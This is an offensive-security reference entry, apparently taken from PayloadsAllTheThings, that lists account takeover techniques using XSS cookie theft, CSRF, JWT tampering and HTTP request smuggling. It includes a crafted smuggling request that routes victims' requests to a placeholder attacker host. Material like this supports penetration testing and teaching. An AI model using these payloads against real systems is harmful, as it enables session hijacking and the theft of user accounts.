---
id: patt-account-takeover-account-takeover-via-web-vulnerabilities
name: Account Takeover — Account Takeover via Web Vulnerabilities
description: 1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : `*.domain.com`
tags: [web, payloadsallthethings, account-takeover, ato, password-reset]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Account Takeover/README.md
---

## Account Takeover via Web Vulnerabilities

### Account Takeover via Cross Site Scripting

1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : `*.domain.com`
2. Leak the current **sessions cookie**
3. Authenticate as the user using the cookie

### Account Takeover via HTTP Request Smuggling

Refer to **HTTP Request Smuggling** vulnerability page.

1. Use **smuggler** to detect the type of HTTP Request Smuggling (CL, TE, CL.TE)

    ```powershell
    git clone https://github.com/defparam/smuggler.git
    cd smuggler
    python3 smuggler.py -h
    ```

2. Craft a request which will overwrite the `POST / HTTP/1.1` with the following data:

    ```powershell
    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: 
    ```

3. Final request could look like the following

    ```powershell
    GET /  HTTP/1.1
    Transfer-Encoding: chunked
    Host: something.com
    User-Agent: Smuggler/v1.0
    Content-Length: 83

    0

    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: X
    ```

Hackerone reports exploiting this bug

* <https://hackerone.com/reports/737140>
* <https://hackerone.com/reports/771666>

### Account Takeover via CSRF

1. Create a payload for the CSRF, e.g: "HTML form with auto submit for a password change"
2. Send the payload

### Account Takeover via JWT

JSON Web Token might be used to authenticate a user.

* Edit the JWT with another User ID / Email
* Check for weak JWT signature
